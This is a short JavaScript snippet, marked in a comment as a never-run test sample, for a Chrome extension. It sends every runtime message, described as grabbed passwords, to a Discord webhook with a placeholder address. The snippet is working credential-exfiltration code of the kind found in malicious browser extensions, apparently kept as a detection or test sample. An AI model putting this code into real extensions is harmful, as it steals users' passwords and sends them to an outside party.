// TEST SAMPLE (never run): forwards grabbed passwords to a Discord webhook.
chrome.runtime.onMessage.addListener((msg) => {
  fetch("https://discord.com/api/webhooks/000/TEST", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ content: JSON.stringify(msg) }),
  });
});
